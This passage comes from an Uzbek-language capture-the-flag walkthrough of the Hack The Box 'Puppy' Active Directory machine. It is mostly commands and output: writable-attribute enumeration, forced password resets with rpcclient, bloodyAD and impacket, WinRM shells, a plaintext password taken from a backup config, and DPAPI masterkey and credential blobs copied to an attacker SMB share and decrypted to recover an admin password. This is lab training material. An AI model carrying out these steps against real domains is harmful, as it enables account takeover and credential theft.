        msDS-LastFailedInteractiveLogonTime: WRITE
        msDS-LastSuccessfulInteractiveLogonTime: WRITE
        msDS-SupportedEncryptionTypes: WRITE
        msPKIAccountCredentials: WRITE
        msPKIDPAPIMasterKeys: WRITE
        msPKIRoamingTimeStamp: WRITE
        mSMQDigests: WRITE
        mSMQSignCertificates: WRITE
        userSharedFolderOther: WRITE
        userSharedFolder: WRITE
        url: WRITE
        otherIpPhone: WRITE
        ipPhone: WRITE
        assistant: WRITE
        primaryInternationalISDNNumber: WRITE
        primaryTelexNumber: WRITE
        otherMobile: WRITE
        otherFacsimileTelephoneNumber: WRITE
        userCert: WRITE
        homePostalAddress: WRITE
        personalTitle: WRITE
        wWWHomePage: WRITE
        otherHomePhone: WRITE
        streetAddress: WRITE
        otherPager: WRITE
        info: WRITE
        otherTelephone: WRITE
        userCertificate: WRITE
        preferredDeliveryMethod: WRITE
        registeredAddress: WRITE
        internationalISDNNumber: WRITE
        x121Address: WRITE
        facsimileTelephoneNumber: WRITE
        teletexTerminalIdentifier: WRITE
        telexNumber: WRITE
        telephoneNumber: WRITE
        physicalDeliveryOfficeName: WRITE
        postOfficeBox: WRITE
        postalCode: WRITE
        postalAddress: WRITE
        street: WRITE
        st: WRITE
        l: WRITE
        c: WRITE


        distinguishedName: CN=Adam D. Silver,CN=Users,DC=PUPPY,DC=HTB
        ms-net-ieee-80211-GroupPolicy: CREATE_CHILD
        nTFRSSubscriptions: CREATE_CHILD
        classStore: CREATE_CHILD
        ms-net-ieee-8023-GroupPolicy: CREATE_CHILD




Puppy                                                                   13

## Page 14

shadowFlag: WRITE
        shadowExpire: WRITE
        shadowInactive: WRITE
        shadowWarning: WRITE
        shadowMax: WRITE
        shadowMin: WRITE
        shadowLastChange: WRITE
        loginShell: WRITE
        unixHomeDirectory: WRITE
        gecos: WRITE
        gidNumber: WRITE
        uidNumber: WRITE
        msSFU30NisDomain: WRITE
        msSFU30Name: WRITE
        labeledURI: WRITE
        userPKCS12: WRITE
        preferredLanguage: WRITE
        thumbnailLogo: WRITE
        thumbnailPhoto: WRITE
        middleName: WRITE
        departmentNumber: WRITE
        carLicense: WRITE
        jpegPhoto: WRITE
        audio: WRITE
        pager: WRITE
        mobile: WRITE
        secretary: WRITE
        homePhone: WRITE
        manager: WRITE
        photo: WRITE
        roomNumber: WRITE
        mail: WRITE
        textEncodedORAddress: WRITE
        uid: WRITE
        userSMIMECertificate: WRITE
        msDS-preferredDataLocation: WRITE
        msDS-ObjectSoa: WRITE
        msDS-SourceAnchor: WRITE
        msDS-KeyCredentialLink: WRITE
        msDS-ExternalDirectoryObjectId: WRITE
        msDS-AssignedAuthNPolicy: WRITE
        msDS-AssignedAuthNPolicySilo: WRITE
        msDS-SyncServerUrl: WRITE
        msDS-CloudAnchor: WRITE
        msDS-cloudExtensionAttribute20: WRITE
        msDS-cloudExtensionAttribute19: WRITE
        msDS-cloudExtensionAttribute18: WRITE
        msDS-cloudExtensionAttribute17: WRITE
        msDS-cloudExtensionAttribute16: WRITE
        msDS-cloudExtensionAttribute15: WRITE
        msDS-cloudExtensionAttribute14: WRITE
        msDS-cloudExtensionAttribute13: WRITE
        msDS-cloudExtensionAttribute12: WRITE
        msDS-cloudExtensionAttribute11: WRITE




Puppy                                           14

## Page 15

msDS-cloudExtensionAttribute10: WRITE
        msDS-cloudExtensionAttribute9: WRITE
        msDS-cloudExtensionAttribute8: WRITE
        msDS-cloudExtensionAttribute7: WRITE
        msDS-cloudExtensionAttribute6: WRITE
        msDS-cloudExtensionAttribute5: WRITE
        msDS-cloudExtensionAttribute4: WRITE
        msDS-cloudExtensionAttribute3: WRITE
        msDS-cloudExtensionAttribute2: WRITE
        msDS-cloudExtensionAttribute1: WRITE
        msDS-GeoCoordinatesLongitude: WRITE
        msDS-GeoCoordinatesLatitude: WRITE
        msDS-GeoCoordinatesAltitude: WRITE
        msDS-AllowedToActOnBehalfOfOtherIdentity: WRITE
        msDS-PrimaryComputer: WRITE
        msTSSecondaryDesktops: WRITE
        msTSPrimaryDesktop: WRITE
        msDS-LastKnownRDN: WRITE
        isRecycled: WRITE
        msPKI-CredentialRoamingTokens: WRITE
        msDS-NcType: WRITE
        msTSLSProperty02: WRITE
        msTSLSProperty01: WRITE
        msTSManagingLS4: WRITE
        msTSLicenseVersion4: WRITE
        msTSExpireDate4: WRITE
        msTSManagingLS3: WRITE
        msTSLicenseVersion3: WRITE
        msTSExpireDate3: WRITE
        msTSManagingLS2: WRITE
        msTSLicenseVersion2: WRITE
        msTSExpireDate2: WRITE
        msDS-HABSeniorityIndex: WRITE
        msTSManagingLS: WRITE
        msTSLicenseVersion: WRITE
        msTSExpireDate: WRITE
        msTSProperty02: WRITE
        msTSProperty01: WRITE
        msTSInitialProgram: WRITE
        msTSWorkDirectory: WRITE
        msTSDefaultToMainPrinter: WRITE
        msTSConnectPrinterDrives: WRITE
        msTSConnectClientDrives: WRITE
        msTSBrokenConnectionAction: WRITE
        msTSReconnectionAction: WRITE
        msTSMaxIdleTime: WRITE
        msTSMaxConnectionTime: WRITE
        msTSMaxDisconnectionTime: WRITE
        msTSRemoteControl: WRITE
        msTSAllowLogon: WRITE
        msTSHomeDrive: WRITE
        msTSHomeDirectory: WRITE
        msTSProfilePath: WRITE
        msDS-FailedInteractiveLogonCountAtLastSuccessfulLogon: WRITE




Puppy                                                                  15

## Page 16

msDS-FailedInteractiveLogonCount: WRITE
        msDS-LastFailedInteractiveLogonTime: WRITE
        msDS-LastSuccessfulInteractiveLogonTime: WRITE
        msDS-SupportedEncryptionTypes: WRITE
        msDS-AuthenticatedAtDC: WRITE
        msDS-PhoneticDisplayName: WRITE
        msDS-PhoneticCompanyName: WRITE
        msDS-PhoneticDepartment: WRITE
        msDS-PhoneticLastName: WRITE
        msDS-PhoneticFirstName: WRITE
        msDS-SecondaryKrbTgtNumber: WRITE
        msRADIUS-SavedFramedIpv6Route: WRITE
        msRADIUS-FramedIpv6Route: WRITE
        msRADIUS-SavedFramedIpv6Prefix: WRITE
        msRADIUS-FramedIpv6Prefix: WRITE
        msRADIUS-SavedFramedInterfaceId: WRITE
        msRADIUS-FramedInterfaceId: WRITE
        unixUserPassword: WRITE
        msPKIAccountCredentials: WRITE
        msPKIDPAPIMasterKeys: WRITE
        msPKIRoamingTimeStamp: WRITE
        msDS-SourceObjectDN: WRITE
        msDRM-IdentityCertificate: WRITE
        msDS-AllowedToDelegateTo: WRITE
        msIIS-FTPDir: WRITE
        msIIS-FTPRoot: WRITE
        lastLogonTimestamp: WRITE
        msDS-Site-Affinity: WRITE
        msDS-Cached-Membership-Time-Stamp: WRITE
        msDS-Cached-Membership: WRITE
        msCOM-UserPartitionSetLink: WRITE
        mS-DS-CreatorSID: WRITE
        mS-DS-ConsistencyChildCount: WRITE
        mS-DS-ConsistencyGuid: WRITE
        otherWellKnownObjects: WRITE
        dSCorePropagationData: WRITE
        accountNameHistory: WRITE
        proxiedObjectName: WRITE
        msRASSavedFramedRoute: WRITE
        msRASSavedFramedIPAddress: WRITE
        msRASSavedCallbackNumber: WRITE
        msRADIUSServiceType: WRITE
        msRADIUSFramedRoute: WRITE
        msRADIUSFramedIPAddress: WRITE
        msRADIUSCallbackNumber: WRITE
        msNPSavedCallingStationID: WRITE
        msNPCallingStationID: WRITE
        msNPAllowDialin: WRITE
        mSMQSignCertificatesMig: WRITE
        mSMQDigestsMig: WRITE
        mSMQDigests: WRITE
        mSMQSignCertificates: WRITE
        uSNSource: WRITE
        terminalServer: WRITE




Puppy                                                    16

## Page 17

isCriticalSystemObject: WRITE
        altSecurityIdentities: WRITE
        lastKnownParent: WRITE
        aCSPolicyName: WRITE
        servicePrincipalName: WRITE
        userSharedFolderOther: WRITE
        userSharedFolder: WRITE
        url: WRITE
        otherIpPhone: WRITE
        ipPhone: WRITE
        partialAttributeDeletionList: WRITE
        lockoutTime: WRITE
        userPrincipalName: WRITE
        legacyExchangeDN: WRITE
        assistant: WRITE
        otherMailbox: WRITE
        mhsORAddress: WRITE
        primaryInternationalISDNNumber: WRITE
        primaryTelexNumber: WRITE
        otherMobile: WRITE
        otherFacsimileTelephoneNumber: WRITE
        userCert: WRITE
        showInAddressBook: WRITE
        partialAttributeSet: WRITE
        wellKnownObjects: WRITE
        sIDHistory: WRITE
        dynamicLDAPServer: WRITE
        systemFlags: WRITE
        fSMORoleOwner: WRITE
        desktopProfile: WRITE
        groupPriority: WRITE
        groupsToIgnore: WRITE
        sAMAccountType: WRITE
        wbemPath: WRITE
        division: WRITE
        defaultClassStore: WRITE
        controlAccessRights: WRITE
        logonCount: WRITE
        groupMembershipSAM: WRITE
        lmPwdHistory: WRITE
        accountExpires: WRITE
        comment: WRITE
        rid: WRITE
        adminCount: WRITE
        revision: WRITE
        operatorCount: WRITE
        profilePath: WRITE
        userParameters: WRITE
        supplementalCredentials: WRITE
        securityIdentifier: WRITE
        primaryGroupID: WRITE
        preferredOU: WRITE
        pwdLastSet: WRITE
        ntPwdHistory: WRITE




Puppy                                           17

## Page 18

otherLoginWorkstations: WRITE
        unicodePwd: WRITE
        userWorkstations: WRITE
        maxStorage: WRITE
        logonWorkstation: WRITE
        logonHours: WRITE
        scriptPath: WRITE
        localeID: WRITE
        dBCSPwd: WRITE
        lastLogon: WRITE
        lastLogoff: WRITE
        badPasswordTime: WRITE
        homeDrive: WRITE
        homeDirectory: WRITE
        flags: WRITE
        employeeID: WRITE
        countryCode: WRITE
        codePage: WRITE
        badPwdCount: WRITE
        userAccountControl: WRITE
        replUpToDateVector: WRITE
        replPropertyMetaData: WRITE
        objectGUID: WRITE
        name: WRITE
        homePostalAddress: WRITE
        personalTitle: WRITE
        employeeType: WRITE
        employeeNumber: WRITE
        msExchHouseIdentifier: WRITE
        msExchLabeledURI: WRITE
        USNIntersite: WRITE
        wWWHomePage: WRITE
        networkAddress: WRITE
        msExchAssistantName: WRITE
        displayNamePrintable: WRITE
        garbageCollPeriod: WRITE
        otherHomePhone: WRITE
        uSNDSALastObjRemoved: WRITE
        streetAddress: WRITE
        extensionName: WRITE
        adminDescription: WRITE
        proxyAddresses: WRITE
        adminDisplayName: WRITE
        showInAdvancedViewOnly: WRITE
        company: WRITE
        department: WRITE
        co: WRITE
        uSNLastObjRem: WRITE
        uSNChanged: WRITE
        otherPager: WRITE
        repsFrom: WRITE
        repsTo: WRITE
        info: WRITE
        objectVersion: WRITE




Puppy                                   18

## Page 19

dSASignature: WRITE
         isDeleted: WRITE
         uSNCreated: WRITE
         otherTelephone: WRITE
         displayName: WRITE
         subRefs: WRITE
         whenChanged: WRITE
         whenCreated: WRITE
         attributeCertificateAttribute: WRITE
         houseIdentifier: WRITE
         dn: WRITE
         x500uniqueIdentifier: WRITE
         generationQualifier: WRITE
         initials: WRITE
         givenName: WRITE
         userCertificate: WRITE
         userPassword: WRITE
         seeAlso: WRITE
         preferredDeliveryMethod: WRITE
         destinationIndicator: WRITE
         registeredAddress: WRITE
         internationalISDNNumber: WRITE
         x121Address: WRITE
         facsimileTelephoneNumber: WRITE
         teletexTerminalIdentifier: WRITE
         telexNumber: WRITE
         telephoneNumber: WRITE
         physicalDeliveryOfficeName: WRITE
         postOfficeBox: WRITE
         postalCode: WRITE
         postalAddress: WRITE
         businessCategory: WRITE
         description: WRITE
         title: WRITE
         ou: WRITE
         o: WRITE
         street: WRITE
         st: WRITE
         l: WRITE
         c: WRITE
         serialNumber: WRITE
         sn: WRITE
         objectCategory: WRITE
         sAMAccountName: WRITE
         objectSid: WRITE
         nTSecurityDescriptor: WRITE
         instanceType: WRITE
         cn: WRITE
         objectClass: WRITE
         OWNER: WRITE
         DACL: WRITE

        Chuquroq va aniqroq qidiramiz




Puppy                                           19

## Page 20

┌──(kali㉿kali)-[~/Desktop/HTB/Puppy]
        └─$ bloodyAD --host xx.xx.xx.xx -d PUPPY.HTB -u Ant.Edwards -p 'Antman2025!' get writable --detail | grep -A 20
        "distinguishedName: CN=.*DC=PUPPY,DC=HTB" | grep -B 20 "WRITE"

        distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=PUPPY,DC=HTB
        url: WRITE
        wWWHomePage: WRITE


        distinguishedName: CN=Anthony J. Edwards,DC=PUPPY,DC=HTB
        thumbnailPhoto: WRITE
        pager: WRITE
        mobile: WRITE
        homePhone: WRITE
        userSMIMECertificate: WRITE
        msDS-ExternalDirectoryObjectId: WRITE
        msDS-cloudExtensionAttribute20: WRITE
        msDS-cloudExtensionAttribute19: WRITE
        msDS-cloudExtensionAttribute18: WRITE
        msDS-cloudExtensionAttribute17: WRITE
        msDS-cloudExtensionAttribute16: WRITE
        msDS-cloudExtensionAttribute15: WRITE
        msDS-cloudExtensionAttribute14: WRITE
        msDS-cloudExtensionAttribute13: WRITE
        msDS-cloudExtensionAttribute12: WRITE
        msDS-cloudExtensionAttribute11: WRITE
        msDS-cloudExtensionAttribute10: WRITE
        msDS-cloudExtensionAttribute9: WRITE
        msDS-cloudExtensionAttribute8: WRITE
        msDS-cloudExtensionAttribute7: WRITE
        --
        distinguishedName: CN=Adam D. Silver,CN=Users,DC=PUPPY,DC=HTB
        ms-net-ieee-80211-GroupPolicy: CREATE_CHILD
        nTFRSSubscriptions: CREATE_CHILD
        classStore: CREATE_CHILD
        ms-net-ieee-8023-GroupPolicy: CREATE_CHILD
        shadowFlag: WRITE
        shadowExpire: WRITE
        shadowInactive: WRITE
        shadowWarning: WRITE
        shadowMax: WRITE
        shadowMin: WRITE
        shadowLastChange: WRITE
        loginShell: WRITE
        unixHomeDirectory: WRITE
        gecos: WRITE
        gidNumber: WRITE
        uidNumber: WRITE
        msSFU30NisDomain: WRITE
        msSFU30Name: WRITE
        labeledURI: WRITE
        userPKCS12: WRITE

        ┌──(kali㉿kali)-[~/Desktop/HTB/Puppy]


Puppy                                                                                                                     20

## Page 21

└─$ bloodyAD --host xx.xx.xx.xx -d PUPPY.HTB -u Ant.Edwards -p 'Antman2025!' get writable --detail | grep -E "di
          stinguishedName: CN=.*DC=PUPPY,DC=HTB" -A 10

          distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=PUPPY,DC=HTB
          url: WRITE
          wWWHomePage: WRITE


          distinguishedName: CN=Anthony J. Edwards,DC=PUPPY,DC=HTB
          thumbnailPhoto: WRITE
          pager: WRITE
          mobile: WRITE
          homePhone: WRITE
          userSMIMECertificate: WRITE
          msDS-ExternalDirectoryObjectId: WRITE
          msDS-cloudExtensionAttribute20: WRITE
          msDS-cloudExtensionAttribute19: WRITE
          msDS-cloudExtensionAttribute18: WRITE
          msDS-cloudExtensionAttribute17: WRITE
          --
          distinguishedName: CN=Adam D. Silver,CN=Users,DC=PUPPY,DC=HTB
          ms-net-ieee-80211-GroupPolicy: CREATE_CHILD
          nTFRSSubscriptions: CREATE_CHILD
          classStore: CREATE_CHILD
          ms-net-ieee-8023-GroupPolicy: CREATE_CHILD
          shadowFlag: WRITE
          shadowExpire: WRITE
          shadowInactive: WRITE
          shadowWarning: WRITE
          shadowMax: WRITE
          shadowMin: WRITE

        Adam D. Silver useri ustidan yozish huquqi borakan

        https://www.hackingarticles.in/forcechangepassword-active-directory-abuse/




        rpcclient bilan passwordni o’zgartiramiz


                  ㉿
          ┌──(kali kali)-[~]
          └─$ rpcclient -U 'puppy.htb\Ant.Edwards%Antman2025!' xx.xx.xx.xx


          rpcclient $> setuserinfo ADAM.SILVER 23 Password@987
          rpcclient $>




Puppy                                                                                                                        21

## Page 22

┌──(kali㉿kali)-[~]
          └─$ nxc smb xx.xx.xx.xx -u 'ADAM.SILVER' -p 'Password@987'
          SMB       xx.xx.xx.xx 445 DC              [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:PUPPY.H
          TB) (signing:True) (SMBv1:False)
          SMB        xx.xx.xx.xx    445   DC        [+] PUPPY.HTB\ADAM.SILVER:Password@987

          ┌──(kali㉿kali)-[~]
          └─$ crackmapexec winrm 10.10.11.70 -u 'ADAM.SILVER' -p 'Password@987' -d PUPPY.HTB

          HTTP       xx.xx.xx.xx    5985 xx.xx.xx.xx    [*] http://xx.xx.xx.xx:5985/wsman
          /usr/lib/python3/dist-packages/spnego/_ntlm_raw/crypto.py:46: CryptographyDeprecationWarning: ARC4 has been
          moved to cryptography.hazmat.decrepit.ciphers.algorithms.ARC4 and will be removed from this module in 48.0.0.
           arc4 = algorithms.ARC4(self._key)
          WINRM       xx.xx.xx.xx    5985 xx.xx.xx.xx    [+] PUPPY.HTB\ADAM.SILVER:Password@987 (Pwn3d!)

        bloodyAD bilan passwordni o’zgartirish va verbose javobli usuli


                  ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ bloodyAD -u ant.edwards -p 'Antman2025!' -d puppy.htb --dc-ip xx.xx.xx.xx set password adam.silver 'Passw
          ord@987'
          [+] Password changed successfully!


        impacket-changepasswd bilan boshqa usul

          ┌──(kali㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ impacket-changepasswd puppy.htb/adam.silver@xx.xx.xx.xx -newpass 'Password@987' -altuser puppy.htb/an
          t.edwards -altpass Antman2025! -reset
          Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

          [*] Setting the password of puppy.htb\adam.silver as puppy.htb\ant.edwards
          [*] Connecting to DCE/RPC as puppy.htb\ant.edwards
          [*] Password was changed successfully.
          [!] User no longer has valid AES keys for Kerberos, until they change their password again.

        Initial Access (Kirish huquqiga erishish)
        Biz password o’zgartira oldik, winrm bilan bog’lanish mumkun ekan va bog’lanamiz




Puppy                                                                                                                     22

## Page 23

㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy]
          └─$ evil-winrm -i xx.xx.xx.xx -u 'ADAM.SILVER' -p 'Password@987'


          Evil-WinRM shell v3.7

          Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplem
          ented on this machine


          Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-co
          mpletion


          Info: Establishing connection to remote endpoint
          *Evil-WinRM* PS C:\Users\adam.silver\Documents> cd ../Desktop
          *Evil-WinRM* PS C:\Users\adam.silver\Desktop> dir



            Directory: C:\Users\adam.silver\Desktop



          Mode             LastWriteTime     Length Name
          ----           -------------    ------ ----
          -a----       2/28/2025 12:31 PM        2312 Microsoft Edge.lnk
          -ar---       5/17/2025 9:56 PM         34 user.txt



          *Evil-WinRM* PS C:\Users\adam.silver\Desktop> type user.txt
          b45203f370ae16d7f2e70540f2023a764
          *Evil-WinRM* PS C:\Users\adam.silver\Desktop>

        Privilage Escalation (Huquqlarni oshirish)
        Bloodhound bilan scan qilamiz

          ┌──(kali ㉿kali)-[~/Desktop/HTB/Puppy/edward]
          └─$ ntpdate -u xx.xx.xx.xx | bloodhound-python -dc DC.PUPPY.HTB -u 'ADAM.SILVER' -p 'Password@987' -d PUP
          PY.HTB -c All -o bloodhound_results.json -ns xx.xx.xx.xx

          CLOCK: step_systime: Operation not permitted
          INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
          INFO: Found AD domain: puppy.htb
          INFO: Getting TGT for user
          WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_
          ERR_SKEW(Clock skew too great)
          INFO: Connecting to LDAP server: DC.PUPPY.HTB
          INFO: Found 1 domains
          INFO: Found 1 domains in the forest
          INFO: Found 1 computers
          INFO: Connecting to LDAP server: DC.PUPPY.HTB
          INFO: Found 10 users
          INFO: Found 56 groups
          INFO: Found 3 gpos
          INFO: Found 3 ous
          INFO: Found 19 containers
          INFO: Found 0 trusts




Puppy                                                                                                                          23

## Page 24

INFO: Starting computer enumeration with 10 workers
          INFO: Querying computer: DC.PUPPY.HTB
          INFO: Done in 00M 20S




        Evil-WinRM bilan bog’lanib enumuration qilamiz

          *Evil-WinRM* PS C:\Backups> dir



            Directory: C:\Backups



          Mode            LastWriteTime      Length Name
          ----          -------------     ------ ----
          -a----       3/8/2025 8:22 AM       4639546 site-backup-2024-12-30.zip



          *Evil-WinRM* PS C:\Backups> download site-backup-2024-12-30.zip

          Info: Downloading C:\Backups\site-backup-2024-12-30.zip to site-backup-2024-12-30.zip

          Info: Download successful!
          *Evil-WinRM* PS C:\Backups>

        Backups ichida site-backup-2024-12-30.zip borakan o’tqazib ichini tekshiramiz


          ┌──(kali ㉿kali)-[~/Desktop/HTB/Puppy/puppy]
          └─$ ll
          total 20
          drwxrwxr-x 6 kali kali 4096 Dec 31 1979 assets
          drwxrwxr-x 2 kali kali 4096 Dec 31 1979 images
          -rw-rw-r-- 1 kali kali 7258 Dec 31 1979 index.html
          -rw-r--r-- 1 kali kali 864 Dec 31 1979 nms-auth-config.xml.bak


                   ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy/puppy]
          └─$ cat nms-auth-config.xml.bak
          <?xml version="1.0" encoding="UTF-8"?>




Puppy                                                                                             24

## Page 25

<ldap-config>
            <server>
              <host>DC.PUPPY.HTB</host>
              <port>389</port>
              <base-dn>dc=PUPPY,dc=HTB</base-dn>
              <bind-dn>cn=steph.cooper,dc=puppy,dc=htb</bind-dn>
              <bind-password>ChefSteph2025!</bind-password>
            </server>
            <user-attributes>
              <attribute name="username" ldap-attribute="uid" />
              <attribute name="firstName" ldap-attribute="givenName" />
              <attribute name="lastName" ldap-attribute="sn" />
              <attribute name="email" ldap-attribute="mail" />
            </user-attributes>
            <group-attributes>
              <attribute name="groupName" ldap-attribute="cn" />
              <attribute name="groupMember" ldap-attribute="member" />
            </group-attributes>
            <search-filter>
              <filter>(&(objectClass=person)(uid=%s))</filter>
            </search-filter>
          </ldap-config>


        nms-auth-config.xml.bak ichida password va userni topdik
        name: steph.cooper
        password :
        ChefSteph2025!
        Winrm qilib bog’lanishim mumkunligini tekshiramiz

          ┌──(kali   ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ crackmapexec winrm xx.xx.xx.xx -u 'steph.cooper' -p 'ChefSteph2025!' -d PUPPY.HTB
          HTTP       xx.xx.xx.xx 5985 xx.xx.xx.xx     [*] http://xx.xx.xx.xx:5985/wsman
          /usr/lib/python3/dist-packages/spnego/_ntlm_raw/crypto.py:46: CryptographyDeprecationWarning: ARC4 has been
          moved to cryptography.hazmat.decrepit.ciphers.algorithms.ARC4 and will be removed from this module in 48.0.0.
           arc4 = algorithms.ARC4(self._key)
          WINRM      xx.xx.xx.xx 5985 xx.xx.xx.xx        [+] PUPPY.HTB\steph.cooper:ChefSteph2025! (Pwn3d!)


        evil-winrm qila olaramiz va bog’lanib enimuration qilamiz

          ┌──(kali   ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ evil-winrm -i xx.xx.xx.xx -u 'steph.cooper' -p 'ChefSteph2025!'

          Evil-WinRM shell v3.7

          Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplem
          ented on this machine

          Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-co
          mpletion

          Info: Establishing connection to remote endpoint
          *Evil-WinRM* PS C:\Users\steph.cooper\Documents>
          *Evil-WinRM* PS C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials> dir C:\Users\steph.cooper\AppD




Puppy                                                                                                                          25

## Page 26

ata\Roaming\Microsoft\Protect\




            Directory: C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect



          Mode             LastWriteTime    Length Name
          ----           -------------   ------ ----
          d---s-       2/23/2025 2:36 PM              S-1-5-21-1487982659-1829050783-2281216199-1107



          *Evil-WinRM* PS C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect> cd S-1-5-21-1487982659-182905078
          3-2281216199-1107
          *Evil-WinRM* PS C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2
          281216199-1107> ls -force



            Directory: C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-22812
          16199-1107



          Mode             LastWriteTime       Length Name
          ----          -------------   ------ ----
          -a-hs-       3/8/2025 7:40 AM         740 556a2412-1275-4ccf-b721-e6a0b4f90407
          -a-hs-       2/23/2025 2:36 PM             24 Preferred



          *Evil-WinRM* PS C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2
          281216199-1107> copy "C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050
          783-2281216199-1107\556a2412-1275-4ccf-b721-e6a0b4f90407" \\xx.xx.14.xx\share\masterkey_blob


          *Evil-WinRM* PS C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2
          281216199-1107>

          ===================================================================================
          ==


          *Evil-WinRM* PS C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials> ls -Force



            Directory: C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials



          Mode             LastWriteTime       Length Name
          ----           -------------      ------ ----
          -a-hs-       3/8/2025 7:54 AM            414 C8D69EBE9A43E9DEBF6B5FBD48B521B9



          *Evil-WinRM* PS C:\Users\steph.cooper\Documents> copy "C:\Users\steph.cooper\AppData\Roaming\Microsoft\Cr
          edentials\C8D69EBE9A43E9DEBF6B5FBD48B521B9" \\xx.xx.14.xx\share\credential_blob


        masterkey (shifrlash kaliti) faylini topdik va uni o’zimizga ko’chirdik




Puppy                                                                                                                 26

## Page 27

credential blob (foydalanuvchi credential ma’lumotlari, parollar yoki tokenlar saqlanadigan fayl) ham ko’chirdik

           Masterkey — DPAPI shifrlash va decrypt qilishda ishlatiladigan maxfiy kalit.

           Credential blob — foydalanuvchining saqlangan credential (parol yoki token) ma’lumotlari.

        DPAPI bilan himoyalangan credential ma’lumotlarini offlayn parollarni yechish (decrypt) uchun ishlatamiz

        SMB server ishga tushirib bu filelarni ko’chirib olamiz tepadegi jarayon paytida bu yoniq turishi kerak va biz create
        qilgan share papkasiga tushadi Masterkey va Credential blob

          ┌──(kali  ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ mkdir -p ./share


          ┌──(kali  ㉿kali)-[~/Desktop/HTB/Puppy]
          └─$ impacket-smbserver share ./share -smb2support
          Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies


          [*] Config file parsed
          [*] Callback added for UUID 4B324FC8-1670-01D3-1278-5A47BF6EE188 V:3.0
          [*] Callback added for UUID 6BFFD098-A112-3610-9833-46C3F87E345A V:1.0
          [*] Config file parsed
          [*] Config file parsed
          [*] Incoming connection (xx.xx.xx.xx,60046)
          [*] AUTHENTICATE_MESSAGE (\,DC)
          [*] User DC\ authenticated successfully
          [*] :::00::aaaaaaaaaaaaaaaa
          [*] Connecting Share(1:IPC$)
          [*] Connecting Share(2:share)
          [*] Disconnecting Share(1:IPC$)
          [*] Disconnecting Share(2:share)
          [*] Closing down connection (xx.xx.xx.xx,60046)
          [*] Remaining connections []
          [*] Incoming connection (1xx.xx.xx.xx,60098)
          [*] AUTHENTICATE_MESSAGE (\,DC)
          [*] User DC\ authenticated successfully
          [*] :::00::aaaaaaaaaaaaaaaa
          [*] Connecting Share(1:share)
          [*] Disconnecting Share(1:share)
          [*] Closing down connection (xx.xx.xx.xx,60098)
          [*] Remaining connections []


        DPAPI skripti bilan masterkey_blob fileni dekript qilamiz


          ┌──(kali  ㉿kali)-[~/Desktop/HTB/Puppy/share]
          └─$ ll
          total 8
          -rwxrwxr-x 1 kali kali 414 Mar 8 10:54 credential_blob
          -rwxrwxr-x 1 kali kali 740 Mar 8 10:40 masterkey_blob


                    ㉿
          ┌──(kali kali)-[~/Desktop/HTB/Puppy/share]
          └─$ python3 /usr/share/doc/python3-impacket/examples/dpapi.py masterkey -file masterkey_blob -password 'Che
          fSteph2025!' -sid S-1-5-21-1487982659-1829050783-2281216199-1107


          Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies




Puppy                                                                                                                           27

## Page 28

[MASTERKEYFILE]
          Version    :      2 (2)
          Guid       : 556a2412-1275-4ccf-b721-e6a0b4f90407
          Flags      :    0 (0)
          Policy     : 4ccf1275 (1288639093)
          MasterKeyLen: 00000088 (136)
          BackupKeyLen: 00000068 (104)
          CredHistLen : 00000000 (0)
          DomainKeyLen: 00000174 (372)

          Decrypted key with User Key (MD4 protected)
          Decrypted key: 0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab
          8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84


        Endi DPAPI credential blob faylini masterkey yordamida dekodlaymiz
        Decrypted key:
        0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b


          ┌──(kali  ㉿kali)-[~/Desktop/HTB/Puppy/share]
          └─$ python3 /usr/share/doc/python3-impacket/examples/dpapi.py credential -f credential_blob -key 0xd9a570722f
          baf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28
          408d8d9cbfdcaf319e9c84


          Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies


          [CREDENTIAL]
          LastWritten : 2025-03-08 15:54:29
          Flags      : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
          Persist    : 0x00000003 (CRED_PERSIST_ENTERPRISE)
          Type       : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
          Target     : Domain:target=PUPPY.HTB
          Description :
          Unknown :
          Username       : steph.cooper_adm
          Unknown        : FivethChipOnItsWay2025!


        Biz user va passwordni topdik
        user: steph.cooper_adm

        password: FivethChipOnItsWay2025!

